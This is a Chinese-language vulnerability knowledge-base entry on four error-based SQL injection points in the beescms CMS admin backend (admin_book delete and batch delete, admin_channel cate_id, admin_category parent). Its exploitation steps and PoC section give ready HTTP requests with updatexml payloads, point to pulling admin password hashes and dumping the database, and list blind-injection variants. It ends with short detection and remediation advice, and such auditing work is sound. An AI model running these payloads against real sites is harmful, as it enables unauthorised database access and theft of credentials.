---
id: web-generic-sqli-beescms-admin-multi-point-numeric-delete-parent-injection
title: beescms 后台多处数字型参数未过滤：admin_book 删除/批量删除、admin_channel cate_id、admin_category parent 直拼 SQL 报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: beescms-backend-numeric-param-multi-point-sqli
aliases:
- beescms 后台注入
- admin_book 注入
- del_all 数组注入
- cate_id 注入
- parent 注入
- 删除接口 id 注入
tags:
- sqli
- php
- mysql
- updatexml
- error-based
- delete
- backend
- cms
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V794
  verified_at: '2026-11-15T01:54:03+08:00'
  notes: 已对照原文与图31-42核对：admin_book del/del_all、admin_channel cate_id、admin_category parent 四处未 intval 直拼 SQL，updatexml 报错回显与原文一致；未复跑，del_all 需带 lang 参数。
---

## 一句话结论

beescms 后台有四个功能点把请求参数不加引号、不做 `intval` 直接拼进 SQL：`admin/admin_book.php?action=del` 的 `id`、同文件 `action=del_all` 的 `all[]` 数组元素、`admin/admin_channel.php?action=del_channel&step=3` 的 `cate_id`、`admin/admin_category.php?action=child` 的 `parent`；它们都处于数字上下文，`addslashes` 对无需引号的 `or updatexml(...)` 无效，配合 `query()` 的报错回显即可读库。

## 原理

- **admin_book.php 单个删除**：`$id=$_GET['id']; $sql="delete from ".DB_PRE."book where id=".$id;`，`id` 直接落在 `where id=` 后，没有引号也没有 `intval`。
- **admin_book.php 批量删除**：`$id=$_POST['all']; foreach($id as $k=>$v){ $sql="delete from ".DB_PRE."book where id=".$v; $mysql->query($sql); }`，`all[]` 的每个元素都直接拼接，数组参数绕过了「单值过滤」类检查，且循环会逐条执行。
- **admin_channel.php 栏目删除**：`$cate_id=$_GET['cate_id'];`，`step=3` 且无待删除文章时执行 `delete from ".DB_PRE."category where cate_parent=".$cate_id` 与 `delete from ".DB_PRE."category where id=".$cate_id`；同一参数两次进入 SQL。
- **admin_category.php 子栏目界面**：文件顶部 `$parent=isset($_REQUEST['parent'])?$_REQUEST['parent']:0;`，`action=child` 分支执行 `select cate_name from ".DB_PRE."category where id=".$parent`；`channel_id` 有 `intval`，`parent` 没有。
- 四个点的共同根因：数字上下文不需要引号，`addsl()`/`addslashes` 只转义 `'`、`"`、`\` 等字符，对 `1 or updatexml(...)`、`1-- ` 这类 payload 完全不生效；正确做法应是 `intval`/参数绑定，而不是转义。
- 报错出口同样来自数据库封装：`query()` 在失败时把 `mysql_error()` 和 SQL 原文拼进错误页；`updatexml(1,concat(0x23,(select ...)),1)` 的非法 XPath 会回显 `#结果`。
- `-- `（短横线短横线空格）注释掉语句剩余部分；在 URL/表单中需写成 `--%20`、`--+` 或 `%23`。批量删除还需要 `lang=cn` 之类的上下文参数，`msg()` 跳转依赖它。

## 触发条件

- 攻击者持有后台会话（或先通过登录注入/会话伪造进入），且账号具备对应权限：`del_channel` 需 `pannel_del`，`action=child` 需 `cate_create`（默认超级管理员满足）。
- 后台 `admin_book.php`、`admin_channel.php`、`admin_category.php` 可访问，数据库错误回显未关闭。
- MySQL 支持 `updatexml`（5.1+），且未被 WAF 拦截。

## 利用步骤

1. 单个删除注入读库：
   `GET /admin/admin_book.php?action=del&id=11 or updatexml(1,concat(0x23,database()),1)--+`
2. 批量删除数组注入：抓一次正常「删除所选」请求，保留 `lang=cn`，把 `all[]` 改成
   `all[]=1 or updatexml(1,concat(0x23,database()),1)--+`，POST 到
   `/admin/admin_book.php?action=del_all&lang=cn`。
3. 栏目删除注入（同参数两处 SQL，第一处即可报错）：
   `GET /admin/admin_channel.php?action=del_channel&step=3&cate_id=111 or updatexml(1,concat(0x23,database()),1)--+`
4. 子栏目查询注入：
   `GET /admin/admin_category.php?action=child&channel_id=111&parent=1111 or updatexml(1,concat(0x23,database()),1)--+`
5. 任选一个点把 `database()` 换成 `(select admin_password from bees_admin limit 1)`、`user()`、`version()` 或 `information_schema` 子查询，逐步拖库。

## PoC

```http
GET /admin/admin_book.php?action=del&id=11%20or%20updatexml(1,concat(0x23,database()),1)--%20 HTTP/1.1
Host: target
Cookie: PHPSESSID=<admin session>
```

```http
POST /admin/admin_book.php?action=del_all&lang=cn HTTP/1.1
Host: target
Cookie: PHPSESSID=<admin session>
Content-Type: application/x-www-form-urlencoded

all%5B%5D=1%20or%20updatexml(1,concat(0x23,database()),1)--%2B&all%5B%5D=1&id=&lang=cn
```

```http
GET /admin/admin_channel.php?action=del_channel&step=3&cate_id=111%20or%20updatexml(1,concat(0x23,database()),1)--%2B HTTP/1.1
Host: target
Cookie: PHPSESSID=<admin session>
```

```http
GET /admin/admin_category.php?action=child&channel_id=111&parent=1111%20or%20updatexml(1,concat(0x23,database()),1)--%2B HTTP/1.1
Host: target
Cookie: PHPSESSID=<admin session>
```

```text
# 任一点回显（节选）
操作数据库失败XPATH syntax error: '#beescms'
sql:delete from bees_book where id=11 or updatexml(1,concat(0x23,database()),1)--
```

## 变体与关联

- 变体：若 `updatexml` 被禁用，改 `extractvalue`、`floor(rand()*2)` 报错或时间盲注；数字上下文下 `or sleep(5)` 也直接可用。
- 变体：批量删除的数组参数还可传二维数组或对象风格键名，观察是否存在 `is_array` 分支遗漏。
- 关联：[[web-generic-sqli-beescms-admin-ajax-order-table-field-update-injection]] 是同一 CMS 的标识符注入形态；[[web-generic-sqli-mysql-escape-function-numeric-context-bypass]] 解释「转义函数在数字上下文无效」的通用原理。
- 边界：参数改为 `intval`/`(int)` 强转或预处理绑定后失效；WAF 或错误回显关闭时降级为盲注。

## 检测与防御

- 检测：后台删除/栏目请求的 `id`、`all[]`、`cate_id`、`parent` 出现空格、`or`、`updatexml`、`--`、`#` 等非数字字符；SQL 报错页包含完整 DELETE/SELECT 语句。
- 修复：所有数字型参数进入 SQL 前做 `intval` 或参数绑定；批量删除先校验数组元素均为整数并逐条预处理。
- 加固：关闭数据库错误回显；删除类操作加 CSRF Token 与二次确认；权限点与参数校验同时做，不能只靠后台登录态隔离。
